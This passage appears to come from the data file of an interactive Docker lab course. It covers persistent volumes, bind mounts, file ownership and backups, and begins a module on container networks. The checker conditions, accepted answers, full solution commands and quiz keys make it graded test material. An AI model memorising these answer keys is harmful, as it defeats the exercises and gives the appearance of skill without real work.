`ships`?",detail:"`docker run -d --name db -e POSTGRES_PASSWORD=quay-88 postgres:16-alpine`",type:"answer_submitted",prompt:"The error message",accept:['relation "ships" does not exist','error: relation "ships" does not exist',"does not exist","/relation .?ships.? does not exist/"],see:{t:"A container forgets",id:"s-a-container-forgets"},near:[{k:"ans",v:"connection refused",html:"It was not ready yet. Wait a moment, and ask again."}],hints:["<code>docker rm -f db</code>, then the command from the task. Give the database a second to start.","Ask again with <code>docker exec db psql -U postgres -c &quot;select * from ships&quot;</code>.","It says: <strong>relation &quot;ships&quot; does not exist</strong>. The new database is empty."],learnHtml:"An update of a container is always the same: remove the old one, start a new one. It sounds harmless. Do it, and look for the ships. Do not worry, you can bring them back later.",answer:{v:'relation "ships" does not exist'},titleHtml:"Do what Lily&#39;s colleague did: remove <code>db</code>, start a new one with the same command, and ask again. What does PostgreSQL say about <code>ships</code>?",detailHtml:"<code>docker run -d --name db -e POSTGRES_PASSWORD=quay-88 postgres:16-alpine</code>"},{id:"anon",title:"The old data is not gone yet. It lies in a volume without a name. How many volumes are there now?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"Volumes",id:"s-volumes"},near:[{k:"ans",v:"1",html:"Did you make the new container already? Then there are more."}],hints:["The command is <code>docker volume ls</code>.","Count the lines below the heading.","There are <strong>2</strong>: the one with the old ships, and the new, empty one."],learnHtml:"The image of PostgreSQL asks for a <strong>volume</strong>, a place outside the container. You gave it no name, so docker invented one, a long number. The new container got a new one. The old data is still there, but who would find it?",answer:{v:"2"},titleHtml:"The old data is not gone yet. It lies in a volume without a name. How many volumes are there now?"},{id:"named",title:"Replace `db` once more. This time, its folder `/var/lib/postgresql/data` lies on a volume called `dbdata`",type:"simulated_state",condition:'running(db) && boxLike(db, Mounts, /"Name":"dbdata"[^}]*\\/var\\/lib\\/postgresql\\/data/)',see:{t:"Volumes",id:"s-volumes"},near:[{k:"if",cond:"box(db) && !running(db)",html:"<code>db</code> has stopped. Read <code>docker logs db</code>. Usually the password is missing."},{k:"if",cond:"volume(dbdata) && box(db) && !boxLike(db, Mounts, /dbdata/)",html:"The volume exists, but the container does not use it. Remove the container, and start it with <code>-v</code>."},{k:"cmd",re:"docker run .*-v \\/?var.*:dbdata",fl:"",html:"The wrong way round. First the volume, then the path in the container."}],hints:["Remove <code>db</code> first. The option is <code>-v</code>, with outside before inside.","<code>-v dbdata:/var/lib/postgresql/data</code>. The rest of the command stays as it was.","<code>docker rm -f db</code>, <code>docker run -d --name db -e POSTGRES_PASSWORD=quay-88 -v dbdata:/var/lib/postgresql/data postgres:16-alpine</code>"],learnHtml:"Give the data a home with a name. PostgreSQL keeps everything in <code>/var/lib/postgresql/data</code>. If you mount a volume with a name there, the next container can use the same one.",answer:{cmds:["docker rm -f db","docker run -d --name db -e POSTGRES_PASSWORD=quay-88 -v dbdata:/var/lib/postgresql/data postgres:16-alpine"]},titleHtml:"Replace <code>db</code> once more. This time, its folder <code>/var/lib/postgresql/data</code> lies on a volume called <code>dbdata</code>"},{id:"load",title:"Load the ships from `~/ships.sql` into the new database",type:"simulated_state",condition:"involLike(dbdata, base/cluster.json, /Skua/)",see:{t:"Volumes",id:"s-volumes"},near:[{k:"if",cond:"box(db) && !running(db)",html:"<code>db</code> has stopped. Read <code>docker logs db</code>."},{k:"cmd",re:"docker exec db psql .*<",fl:"",html:"Without <code>-i</code>, nothing arrives in the container. Write <code>docker exec -i db ...</code>."}],hints:["<code>docker exec -i db psql -U postgres</code>, and then the file.","<code>&lt;</code> sends a file into a command.","<code>docker exec -i db psql -U postgres &lt; ~/ships.sql</code>. It answers CREATE TABLE and INSERT 0 4. If it says that the connection failed, the database is still starting: wait two seconds, and try again."],learnHtml:"The file ships.sql is on files01, and psql is in the container. With <code>-i</code>, <code>docker exec</code> passes on what comes from the keyboard, or from a file with <code>&lt;</code>.",answer:{cmds:["sleep 2; docker exec -i db psql -U postgres < ~/ships.sql"]},titleHtml:"Load the ships from <code>~/ships.sql</code> into the new database"},{id:"survive",title:"Now the real test: remove `db`, and start it again with the same volume. The ships are still there",type:"simulated_state",condition:"running(db) && saysLike(db, /Skipping initialization/) && involLike(dbdata, base/cluster.json, /Skua/) && typed(/select/i)",see:{t:"Volumes",id:"s-volumes"},near:[{k:"if",cond:"running(db) && !boxLike(db, Mounts, /dbdata/)",html:"This db has no named volume again. That is how the data got lost. Remove it, and add <code>-v dbdata:/var/lib/postgresql/data</code>."}],hints:["Remove <code>db</code>, and use exactly the same command as before, with the volume.","Then ask for the ships.","<code>docker rm -f db</code>, <code>docker run -d --name db -e POSTGRES_PASSWORD=quay-88 -v dbdata:/var/lib/postgresql/data postgres:16-alpine</code>, <code>docker exec db psql -U postgres -c &quot;select * from ships&quot;</code>"],learnHtml:"Do the same update that destroyed the data before. The logs of PostgreSQL will tell you that it has found a database, and does not make a new one.",answer:{cmds:["docker rm -f db","docker run -d --name db -e POSTGRES_PASSWORD=quay-88 -v dbdata:/var/lib/postgresql/data postgres:16-alpine",'sleep 1; docker exec db psql -U postgres -c "select * from ships"']},titleHtml:"Now the real test: remove <code>db</code>, and start it again with the same volume. The ships are still there"},{id:"bind",title:"Start nginx as `site` on port 8080. It shows the folder `~/site` of files01, and may only read it",detail:"nginx looks for its pages in `/usr/share/nginx/html`.",type:"simulated_state",condition:"running(site) && boxLike(site, HostConfig.Binds, /\\/home\\/learner\\/site:\\/usr\\/share\\/nginx\\/html\\/?:ro/) && boxLike(site, HostConfig.PortBindings, /8080/)",see:{t:"Bind mounts",id:"s-bind-mounts"},near:[{k:"if",cond:"running(site) && boxLike(site, HostConfig.Binds, /html/) && !boxLike(site, HostConfig.Binds, /:ro/)",html:"It works, but nginx may change your files. Make a new one with <code>:ro</code> at the end of <code>-v</code>."},{k:"if",cond:'running(site) && boxLike(site, Mounts, /"Type":"volume"/)',html:"That is a volume, not your folder. A folder of the host begins with <code>/</code>, <code>./</code> or <code>~/</code>."}],hints:["Before the colon a path instead of a name, and <code>:ro</code> at the end.","<code>-v ~/site:/usr/share/nginx/html:ro</code>, and <code>-p 8080:80</code>.","<code>docker run -d --name site -p 8080:80 -v ~/site:/usr/share/nginx/html:ro nginx:1.27-alpine</code>"],learnHtml:"A web page is written by people, so it should lie in a folder where they can reach it. A <strong>bind mount</strong> shows this folder in the container. nginx only has to read it, so give it no more than that.",answer:{cmds:["docker run -d --name site -p 8080:80 -v ~/site:/usr/share/nginx/html:ro nginx:1.27-alpine"]},titleHtml:"Start nginx as <code>site</code> on port 8080. It shows the folder <code>~/site</code> of files01, and may only read it",detailHtml:"nginx looks for its pages in <code>/usr/share/nginx/html</code>."},{id:"live",title:"Change `version 1` to `version 2` in `~/site/index.html`, and open the page. No new container is needed",type:"simulated_state",condition:"has(/home/learner/site/index.html, /version 2/) && web ~ /^200 site .*version 2/s",see:{t:"Bind mounts",id:"s-bind-mounts"},near:[{k:"if",cond:"has(/home/learner/site/index.html, /version 2/)",html:"The file is changed. Now open the page: <code>curl localhost:8080</code>."}],hints:["Change the file on files01, with an editor or with <code>sed</code>.","<code>sed -i &#39;s/version 1/version 2/&#39; ~/site/index.html</code>","After that: <code>curl localhost:8080</code>"],learnHtml:"Both sides see the same file. So you can change the page while nginx is running. This is also how developers work: the code lies on their computer, and the container runs it.",answer:{cmds:["sed -i 's/version 1/version 2/' ~/site/index.html","curl localhost:8080"]},titleHtml:"Change <code>version 1</code> to <code>version 2</code> in <code>~/site/index.html</code>, and open the page. No new container is needed"},{id:"readonly",title:"Try to create a file in that folder from inside: `docker exec site touch /usr/share/nginx/html/x`. Which error do you get?",type:"answer_submitted",prompt:"The message",accept:["read-only file system","/read-only file system/"],see:{t:"Bind mounts",id:"s-bind-mounts"},near:[{k:"ans",v:"permission denied",html:"That would be a question of users. Here the whole folder is locked. Read the message again."}],hints:["Run the command from the task.","The message stands after the last colon.","It says <strong>Read-only file system</strong>."],learnHtml:"Test the lock. Even root in the container cannot write there now. If a stranger gets into the web server, the pages stay as they are.",answer:{v:"read-only file system"},titleHtml:"Try to create a file in that folder from inside: <code>docker exec site touch /usr/share/nginx/html/x</code>. Which error do you get?"},{id:"owner",title:"Let an `alpine:3.20` container write the date into `~/reports/today.txt`. The file must belong to you, not to root",type:"simulated_state",condition:"owner(/home/learner/reports/today.txt, learner) && typed(/docker (container )?run\\b(?=.*\\s(-u|--user)[ =]?\\S)(?=.*reports).*sh -c/)",see:{t:"Who owns the files?",id:"s-who-owns-the-files"},near:[{k:"if",cond:"owner(/home/learner/reports/today.txt, root)",html:"The file belongs to root. Remove it with <code>sudo rm</code>, and run the container with your own numbers: <code>-u $(id -u):$(id -g)</code>."},{k:"cmd",re:"docker run .*alpine:3\\.20 date *>",fl:"",html:"Here your own shell writes the file, not the container. Put the whole command into quotes: <code>sh -c &#39;date &gt; /out/today.txt&#39;</code>."}],hints:["Try it without anything special first, and look with <code>ls -l ~/reports</code>.","<code>-u</code> sets the user. <code>$(id -u):$(id -g)</code> puts in your numbers.","<code>docker run --rm -u $(id -u):$(id -g) -v ~/reports:/out alpine:3.20 sh -c &#39;date &gt; /out/today.txt&#39;</code>"],learnHtml:"Now the other direction: a container writes for you. By default its program is root, number 0, and the kernel counts in numbers. So the file would belong to root on files01, too.",answer:{cmds:["docker run --rm -u $(id -u):$(id -g) -v ~/reports:/out alpine:3.20 sh -c 'date > /out/today.txt'"]},titleHtml:"Let an <code>alpine:3.20</code> container write the date into <code>~/reports/today.txt</code>. The file must belong to you, not to root"},{id:"backup",title:"Pack the volume `dbdata` into the archive `~/dbdata.tgz`, with the help of a container",type:"simulated_state",condition:"exists(/home/learner/dbdata.tgz) && volume(dbdata)",see:{t:"Backup",id:"s-backup"},near:[{k:"cmd",re:"docker run .*-v ~:\\/backup",fl:"",html:"The shell does not understand <code>~</code> directly before a colon. Write <code>&quot;$HOME&quot;:/backup</code>."}],hints:["The volume goes to <code>/data</code>, your home folder to <code>/backup</code>. Both paths are free to choose.","<code>tar czf /backup/dbdata.tgz -C /data .</code> packs everything below /data.","<code>docker stop db</code>, then <code>docker run --rm -v dbdata:/data:ro -v &quot;$HOME&quot;:/backup alpine:3.20 tar czf /backup/dbdata.tgz -C /data .</code>, then <code>docker start db</code>"],learnHtml:"A volume survives the container, but not a broken disk. A helper container gets two mounts: the volume, and your folder. <code>tar</code> packs one into the other. For a clean copy, stop the database during that time.",answer:{cmds:["docker stop db",'docker run --rm -v dbdata:/data:ro -v "$HOME":/backup alpine:3.20 tar czf /backup/dbdata.tgz -C /data .',"docker start db"]},titleHtml:"Pack the volume <code>dbdata</code> into the archive <code>~/dbdata.tgz</code>, with the help of a container"},{id:"prune",title:"Clean up: remove the volumes without a name. `dbdata` has to stay",type:"simulated_state",condition:"volume(dbdata) && volcount(1)",see:{t:"Volumes",id:"s-volumes"},near:[{k:"cmd",re:"docker volume prune.* (-a|--all)",fl:"",html:"Careful! With <code>-a</code>, named volumes go as well, if no container uses them at this moment."},{k:"if",cond:"novolume(dbdata)",html:"dbdata is gone, and the ships with it. Good that this is a simulation. Do you have your archive? Load ships.sql again."}],hints:["<code>docker volume prune</code>, and read the warning before you say y.","If one is left, does a container still use it? The present <code>db</code> uses <code>dbdata</code>.","<code>docker volume prune</code>, y. <code>docker volume ls</code> shows only dbdata."],learnHtml:"The nameless volumes of your experiments are still there. <code>prune</code> removes those that no container uses. Named volumes are safe, unless you add <code>-a</code>.",answer:{cmds:["docker volume prune"]},titleHtml:"Clean up: remove the volumes without a name. <code>dbdata</code> has to stay"}],flags:[],quiz:[{id:"q1",prompt:"What happens to a named volume when you run `docker rm` on the container that uses it?",options:["It is emptied","It becomes an image","It is deleted, too","It stays"],correct:3,explanation:"Named volumes live on their own. Even `docker rm -v` removes only the nameless ones.",promptHtml:"What happens to a named volume when you run <code>docker rm</code> on the container that uses it?",optionsHtml:["It is emptied","It becomes an image","It is deleted, too","It stays"],explHtml:"Named volumes live on their own. Even <code>docker rm -v</code> removes only the nameless ones."},{id:"q2",prompt:"What is the difference between `-v data:/x` and `-v /data:/x`?",options:["The first one can only be read","There is none, docker treats both alike","A folder of the host, and a volume","A volume, and a folder of the host"],correct:3,explanation:"A slash or a dot at the beginning means a folder of the host. This is a bind mount.",promptHtml:"What is the difference between <code>-v data:/x</code> and <code>-v /data:/x</code>?",optionsHtml:["The first one can only be read","There is none, docker treats both alike","A folder of the host, and a volume","A volume, and a folder of the host"],explHtml:"A slash or a dot at the beginning means a folder of the host. This is a bind mount."},{id:"q3",prompt:"Which mount gives a container the power over the whole host?",options:["--tmpfs /tmp","-v /var/run/docker.sock:/var/run/docker.sock","-v ./site:/site:ro","-v data:/data"],correct:1,explanation:"Whoever can talk to the docker socket can start any container, also one that mounts the disk of the host. It is the same as being root.",promptHtml:"Which mount gives a container the power over the whole host?",optionsHtml:["--tmpfs /tmp","-v /var/run/docker.sock:/var/run/docker.sock","-v ./site:/site:ro","-v data:/data"],explHtml:"Whoever can talk to the docker socket can start any container, also one that mounts the disk of the host. It is the same as being root."},{id:"q4",prompt:"Why should you stop a database, or use its own tool, before you copy its volume?",options:["Docker refuses to copy a volume in use","Files may change during the copy","The copy would get the same port","The copy would be larger than the original"],correct:1,explanation:"`pg_dump` asks the database for a consistent copy, and works while it is running.",promptHtml:"Why should you stop a database, or use its own tool, before you copy its volume?",optionsHtml:["Docker refuses to copy a volume in use","Files may change during the copy","The copy would get the same port","The copy would be larger than the original"],explHtml:"<code>pg_dump</code> asks the database for a consistent copy, and works while it is running."},{id:"q5",prompt:"A container writes files into a bind mount, and they belong to root. What helps?",options:["`--rm`, so that the files are removed at the end","A named volume with the same path","`-u $(id -u):$(id -g)` at the start","`chmod 777` on the folder, after every start"],correct:2,explanation:"Linux compares user numbers, and the kernel is shared. User 0 in the container is user 0 on the host.",promptHtml:"A container writes files into a bind mount, and they belong to root. What helps?",optionsHtml:["<code>--rm</code>, so that the files are removed at the end","A named volume with the same path","<code>-u $(id -u):$(id -g)</code> at the start","<code>chmod 777</code> on the folder, after every start"],explHtml:"Linux compares user numbers, and the kernel is shared. User 0 in the container is user 0 on the host."}],groups:[{title:"How to lose a database",checks:["count","lose","anon"]},{title:"Data in a safe place",checks:["named","load","survive"]},{title:"Files of the host",checks:["bind","live","readonly","owner"]},{title:"Keep it, and clean up",checks:["backup","prune"]}],walk:`<ol>
<li><code>docker exec db psql -U postgres -c &quot;select * from ships&quot;</code>: 3 ships</li>
<li><code>docker rm -f db</code>, <code>docker run -d --name db -e POSTGRES_PASSWORD=quay-88 postgres:16-alpine</code>, ask again: relation &quot;ships&quot; does not exist</li>
<li><code>docker volume ls</code>: 2</li>
<li><code>docker rm -f db</code>, then the same command with <code>-v dbdata:/var/lib/postgresql/data</code></li>
<li><code>docker exec -i db psql -U postgres &lt; ~/ships.sql</code></li>
<li><code>docker rm -f db</code>, the same command as in 4, and ask again</li>
<li><code>docker run -d --name site -p 8080:80 -v ~/site:/usr/share/nginx/html:ro nginx:1.27-alpine</code></li>
<li><code>sed -i &#39;s/version 1/version 2/&#39; ~/site/index.html</code>, <code>curl localhost:8080</code></li>
<li>Read-only file system</li>
<li>The command from &quot;Who owns the files?&quot;</li>
<li><code>docker stop db</code>, the command from &quot;Backup&quot; in your home folder, <code>docker start db</code></li>
<li><code>docker volume prune</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Why a container forgets</li>
<li>How to use volumes and bind mounts</li>
<li>Who owns the files that a container writes</li>
<li>How to back up a volume, and how to clean up</li>
</ul>
<h2 id="s-a-container-forgets">A container forgets</h2>
<p>Everything that a container writes goes into its own thin layer. When you remove the container, the layer is gone. An update means: remove the old container, start a new one. So all data that has to survive must lie somewhere else.</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Volume</th>
<th>Bind mount</th>
<th>tmpfs</th>
</tr>
</thead>
<tbody><tr>
<td>Written as</td>
<td><code>-v dbdata:/path</code></td>
<td><code>-v /home/me/site:/path</code></td>
<td><code>--tmpfs /path</code></td>
</tr>
<tr>
<td>Lies</td>
<td>In a place that docker manages</td>
<td>In a folder of the host that you choose</td>
<td>In memory</td>
</tr>
<tr>
<td>Good for</td>
<td>Databases, uploads, all data of programs</td>
<td>Settings, source code, web pages</td>
<td>Secrets and temporary files</td>
</tr>
<tr>
<td>Survives the container</td>
<td>Yes</td>
<td>Yes</td>
<td>No</td>
</tr>
</tbody></table></div>
<p>The order is always <strong>outside:inside</strong>. A name means a volume. A path that begins with <code>/</code> or <code>.</code> means a folder of the host. If the folder does not exist, docker creates it, empty, and it belongs to root. That is a common trap after a spelling mistake.</p>
<h2 id="s-volumes">Volumes</h2>
<pre><code>docker volume create dbdata
docker run -d --name db -e POSTGRES_PASSWORD=... -v dbdata:/var/lib/postgresql/data postgres:16-alpine
</code></pre>
<p>If the volume does not exist yet, <code>docker run</code> makes it. When an empty volume is used for the first time, docker copies the files of the image at this place into it.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>docker volume ls</code></td>
<td>Lists volumes</td>
</tr>
<tr>
<td><code>docker volume inspect dbdata</code></td>
<td>Shows where it lies: <code>/var/lib/docker/volumes/dbdata/_data</code></td>
</tr>
<tr>
<td><code>docker volume rm dbdata</code></td>
<td>Deletes it, if no container uses it</td>
</tr>
<tr>
<td><code>docker volume prune</code></td>
<td>Deletes nameless volumes that are not used. With <code>-a</code>, the named ones, too</td>
</tr>
</tbody></table></div>
<p>Some images, like PostgreSQL, declare a volume themselves. Without <code>-v</code>, docker then makes a <strong>nameless volume</strong> with a long number. The data still exists after <code>docker rm</code>, but nobody finds it, and the new container gets a new one. That is how ships disappear.</p>
<p>Newer versions of PostgreSQL images use another folder. From version 18 on, the documentation of the image says to mount <code>/var/lib/postgresql</code>. Always read the page of the image.</p>
<h2 id="s-bind-mounts">Bind mounts</h2>
<p>A <strong>bind mount</strong> shows a folder of the host inside the container. Both see the same files at the same time. A change is visible at once, without a new container.</p>
<pre><code>docker run -d --name site -p 8080:80 -v ~/site:/usr/share/nginx/html:ro nginx:1.27-alpine
</code></pre>
<p><code>:ro</code> means <strong>read only</strong>. Use it whenever the program only has to read. If somebody breaks into the web server, they still cannot change your pages.</p>
<p>The longer form does the same, and complains when the folder is missing:
<code>--mount type=bind,source=/home/learner/site,target=/usr/share/nginx/html,readonly</code></p>
<p>Be careful what you mount. <code>/</code>, <code>/etc</code> or the socket <code>/var/run/docker.sock</code> give a container the power over the whole host.</p>
<h2 id="s-who-owns-the-files">Who owns the files?</h2>
<p>Host and container share one kernel, and the kernel knows only numbers. A process with number 0 in the container writes files that belong to number 0 on the host, and that is root. Then you cannot change your own reports any more.</p>
<pre><code>docker run --rm -u $(id -u):$(id -g) -v ~/reports:/out alpine:3.20 sh -c &#39;date &gt; /out/today.txt&#39;
</code></pre>
<p><code>-u</code> sets the user for the program. <code>$(id -u)</code> puts your own number there. The quotes around the last part are important: without them, the shell of the host would do the <code>&gt;</code>.</p>
<h2 id="s-backup">Backup</h2>
<p>A small container can read a volume and write an archive into a folder of the host:</p>
<pre><code>docker run --rm -v dbdata:/data:ro -v &quot;$PWD&quot;:/backup alpine:3.20 tar czf /backup/dbdata.tgz -C /data .
</code></pre>
<p>Two mounts: the volume, read only, and the present folder. <code>tar</code> packs one into the other. To restore, mount an empty volume and unpack with <code>tar xzf</code>.</p>
<p>For a database, this is safe only while it is stopped. While it is running, use its own tool:</p>
<pre><code>docker exec db pg_dump -U postgres postgres &gt; ships-backup.sql
</code></pre>
<p>And the old rule is still true: a backup that you have never restored is only a hope.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.docker.com/engine/storage/volumes/" target="_blank" rel="noopener noreferrer">Volumes, Docker documentation</a></li>
<li><a href="https://docs.docker.com/engine/storage/bind-mounts/" target="_blank" rel="noopener noreferrer">Bind mounts</a></li>
<li><a href="https://hub.docker.com/_/postgres" target="_blank" rel="noopener noreferrer">The PostgreSQL image</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"everest",title:"Look Ma, no backup",story:"In 2009, the bookmark site Ma.gnolia lost its database and its backup in one night. The backup was only a copy of the running files, so the damage had been copied, too. The site with all bookmarks of its members never came back in its old form.",clue:"Delete the volume `dbdata` without mercy, or at least try: `docker volume rm dbdata`.",when:"tried(/docker volume (rm|remove) .*dbdata/)",link:["Ma.gnolia","https://en.wikipedia.org/wiki/Gnolia"],clueHtml:"Delete the volume <code>dbdata</code> without mercy, or at least try: <code>docker volume rm dbdata</code>."},{id:"elephant",title:"An elephant never forgets",story:"The PostgreSQL elephant is called Slonik, which is Russian for little elephant. He was chosen because elephants never forget. The project itself remembers well: its first code is from 1986, when it was the successor of a database named Ingres. Post-Ingres, Postgres.",clue:"Ask the database for its version: `select version()`, or start `psql` with `--version`.",when:"tried(/select version|psql.*(--version|-V\\b)/i)",link:["History of PostgreSQL","https://www.postgresql.org/docs/current/history.html"],clueHtml:"Ask the database for its version: <code>select version()</code>, or start <code>psql</code> with <code>--version</code>."},{id:"ramdisk",title:"Gone when the light goes out",story:"With `--tmpfs`, a folder lies only in memory. Some VPN companies run whole servers this way, on purpose: no disk, nothing to seize. In 2017, police in Turkey took a server of a VPN provider in a murder case, and found no logs on it.",clue:"Give a container a folder that lies only in memory.",when:"typed(/docker (container )?(run|create) .*(--tmpfs|type=tmpfs)/)",link:["tmpfs mounts","https://docs.docker.com/engine/storage/tmpfs/"],clueHtml:"Give a container a folder that lies only in memory."}]},{schema_version:1,id:"09-container-networks",title:"Containers that talk",summary:"Let containers find each other by name, open only the doors that you need, and lock a database away from the rest of the world.",track:"core",difficulty:"intermediate",estimated_minutes:45,tags:["docker","networks","ports","dns","segmentation"],objectives:["Say why names do not work on the default bridge","Make a network and join containers to it","Publish a port for one address only","Cut a network off from the outside","Debug from inside a network"],standards:{nist:["SP 800-190"],mitre_attack:["T1046","T1133"],cis:["Control 12"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["containers"],world:{admin:!0},apps:["terminal","boxview","guide"],open:["terminal"],banner:!1,notify:{title:"The counter says: no cache",body:"From ops: the berth API should count its visitors in Redis, but it cannot find it. And the security scan says that a database on files01 is open for the whole office. Whose is it?",icon:"report"},docker:{images:["alpine:3.20","nginx:1.27-alpine"],run:["docker run -d --name cache redis:7-alpine","docker run -d --name api -p 8080:8080 -e CACHE_HOST=cache registry.harbourline.lab/berth-api:1.5","docker run -d --name debug-db -p 5432:5432 -e POSTGRES_PASSWORD=test postgres:16-alpine"],ago:2}},checks:[{id:"fail",title:"`api` should talk to `cache`. Let `api` ping `cache` by its name",type:"simulated_state",condition:'ping-fail == "api cache"',see:{t:"Names",id:"s-names"},near:[{k:"cmd",re:"^ping .*cache",fl:"",html:"This asks files01, not <code>api</code>. Put <code>docker exec api</code> in front."}],hints:["You run a command in a container with <code>docker exec</code>.","The command is <code>ping -c 1</code> and the name.","<code>docker exec api ping -c 1 cache</code> answers: bad address. The name is unknown."],learnHtml:"<code>api</code> has the variable <code>CACHE_HOST=cache</code>, so it looks for a computer with this name. Test the connection from the place where the fault is: from inside <code>api</code>.",answer:{cmds:["docker exec api ping -c 1 cache"]},titleHtml:"<code>api</code> should talk to <code>cache</code>. Let <code>api</code> ping <code>cache</code> by its name"},{id:"byip",title:"So the name does not work. Which IP address does `cache` have?",type:"answer_submitted",prompt:"Address",accept:["172.17.0.2","172.17.0.2/16"],see:{t:"Names",id:"s-names"},near:[{k:"ans",v:"172.17.0.3",html:"That is <code>api</code>. Ask for <code>cache</code>."},{k:"ans",v:"172.17.0.1",html:"That is files01, the gateway of this network."}],hints:["<code>docker inspect</code> knows it.","<code>docker inspect cache | grep IPAddress</code>","It is <strong>172.17.0.2</strong>. <code>docker exec api ping -c 1 172.17.0.2</code> works."],learnHtml:"Both containers are in the default network, so they could reach each other. Only the names are missing. You could use the address, but it can change with the next container.",answer:{v:"172.17.0.2"},titleHtml:"So the name does not work. Which IP address does <code>cache</code> have?"},{id:"create",title:"Make a network of your own, called `harbour`",type:"simulated_state",condition:"network(harbour)",see:{t:"Names",id:"s-names"},near:[],hints:["The command begins with <code>docker network</code>.","<code>docker network create</code> and the name.","<code>docker network create harbour</code>"],learnHtml:"In a network that you make yourself, docker answers questions about names. Every application should have one. It also keeps strangers out.",answer:{cmds:["docker network create harbour"]},titleHtml:"Make a network of your own, called <code>harbour</code>"},{id:"join",title:"Connect `cache` and `api` to it, while they are running",type:"simulated_state",condition:"innet(cache, harbour) && innet(api, harbour)",see:{t:"Names",id:"s-names"},near:[{k:"if",cond:"innet(cache, harbour) && !innet(api, harbour)",html:"<code>cache</code> is in. Now <code>api</code>."},{k:"if",cond:"innet(api, harbour) && !innet(cache, harbour)",html:"<code>api</code> is in. Now <code>cache</code>."},{k:"cmd",re:"network connect (cache|api) harbour",fl:"",html:"The other way round: first the network, then the container."}],hints:["<code>docker network connect</code>, first the network, then the container.","Do it twice, for <code>cache</code> and for <code>api</code>.","<code>docker network connect harbour cache</code>, <code>docker network connect harbour api</code>"],learnHtml:"A running container can join a network without a restart. It gets a second network card, and keeps the first one. Both of them have to be in the new network.",answer:{cmds:["docker network connect harbour cache","docker network connect harbour api"]},titleHtml:"Connect <code>cache</code> and <code>api</code> to it, while they are running"},{id:"visits",title:"Now open `http://localhost:8080/count`. The counter works",type:"simulated_state",condition:"web ~ /^200 api \\/count .*visits/",see:{t:"Names",id:"s-names"},near:[{k:"if",cond:"web ~ /no cache/",html:"Still no cache. Are both containers in the network <code>harbour</code>? <code>docker network inspect harbour</code> shows it."}],hints:["Use <code>curl</code> on files01.","<code>curl localhost:8080/count</code>","<code>curl localhost:8080/count</code> prints the number of visits. Each call adds one."],learnHtml:"Now the API should find Redis. Redis is a small, fast store in memory, and here it counts the visitors.",answer:{cmds:["curl localhost:8080/count"]},titleHtml:"Now open <code>http://localhost:8080/count</code>. The counter works"},{id:"dns",title:"Who answers questions about names inside `api`? Look into its `/etc/resolv.conf`. Which address is the nameserver?",type:"answer_submitted",prompt:"Address",accept:["127.0.0.11"],see:{t:"Names",id:"s-names"},near:[{k:"ans",v:"10.20.4.2",html:"That is the DNS server of the office. It is there when the container is only in the default network."},{k:"ans",v:"127.0.0.53",html:"That is files01. Look inside the container."}],hints:["Print the file with <code>cat</code>, inside <code>api</code>.","<code>docker exec api cat /etc/resolv.conf</code>","The nameserver is <strong>127.0.0.11</strong>, docker&#39;s own DNS server."],learnHtml:"How does it work? The file <code>/etc/resolv.conf</code> tells a Linux system whom to ask for names. In a container, docker writes this file.",answer:{v:"127.0.0.11"},titleHtml:"Who answers questions about names inside <code>api</code>? Look into its <code>/etc/resolv.conf</code>. Which address is the nameserver?"},{id:"local",title:"The API is only for programs on files01. Replace `api` by a container that is in `harbour`, and whose port 8080 only files01 itself can reach",type:"simulated_state",condition:"running(api) && innet(api, harbour) && boxLike(api, HostConfig.PortBindings, /127\\.0\\.0\\.1.*8080/)",see:{t:"Published ports",id:"s-published-ports"},near:[{k:"if",cond:"running(api) && boxLike(api, HostConfig.PortBindings, /127\\.0\\.0\\.1/) && !innet(api, harbour)",html:"The port is right. But the container is not in <code>harbour</code>, so it will not find the cache. Connect it."},{k:"if",cond:"running(api) && innet(api, harbour) && !boxLike(api, HostConfig.PortBindings, /127\\.0\\.0\\.1/)",html:"The network is right. Now the port: <code>docker ps</code> should show 127.0.0.1 in front of it."}],hints:["<code>127.0.0.1</code> is the address that only the computer itself can reach.","<code>-p 127.0.0.1:8080:8080</code> and <code>--network harbour</code>. Do not forget <code>-e CACHE_HOST=cache</code>.","<code>docker rm -f api</code>, <code>docker run -d --name api --network harbour -p 127.0.0.1:8080:8080 -e CACHE_HOST=cache registry.harbourline.lab/berth-api:1.5</code>"],learnHtml:"Port 8080 is open for the whole office at the moment. Only programs on files01 need it. With an address in front of the port, docker opens it only there. Ports are fixed, so you need a new container. It can go into the right network at once.",answer:{cmds:["docker rm -f api","docker run -d --name api --network harbour -p 127.0.0.1:8080:8080 -e CACHE_HOST=cache registry.harbourline.lab/berth-api:1.5"]},titleHtml:"The API is only for programs on files01. Replace <code>api</code> by a container that is in <code>harbour</code>, and whose port 8080 only files01 itself can reach"},{id:"whose",title:"And the open database? Which container publishes a port to the whole office?",type:"answer_submitted",prompt:"Name",accept:["debug-db"],see:{t:"Published ports",id:"s-published-ports"},near:[{k:"ans",v:"cache",html:"6379/tcp has no arrow. It is only a note, and not published."},{k:"ans",v:"api",html:"You have closed that one: 127.0.0.1."}],hints:["Look at the column PORTS.","You look for <code>0.0.0.0:</code> in front of the port, and an arrow.","It is <strong>debug-db</strong>: 0.0.0.0:5432. And its password is test."],learnHtml:"The scan found a database. <code>docker ps</code> shows for each port who may use it. <code>0.0.0.0</code> means all network cards, so everybody. Even the firewall ufw would not help, because docker passes this traffic by.",answer:{v:"debug-db"},titleHtml:"And the open database? Which container publishes a port to the whole office?"},{id:"internal",title:"Make a network `backstage` that has no way out",type:"simulated_state",condition:"network(backstage) && netis(backstage, Internal, true)",see:{t:"A network without a way out",id:"s-a-network-without-a-way-out"},near:[{k:"if",cond:"network(backstage) && !netis(backstage, Internal, true)",html:"This network has a way out. Remove it with <code>docker network rm backstage</code>, and make it again with <code>--internal</code>."}],hints:["It is the same command as before, with one more option.","The option is <code>--internal</code>.","<code>docker network create --internal backstage</code>"],learnHtml:"A database has no reason to call the internet or the office. An internal network connects containers, and leads nowhere else.",answer:{cmds:["docker network create --internal backstage"]},titleHtml:"Make a network <code>backstage</code> that has no way out"},{id:"move",title:"Replace `debug-db` by a container that is only in `backstage`, and publishes nothing",type:"simulated_state",condition:"running(debug-db) && 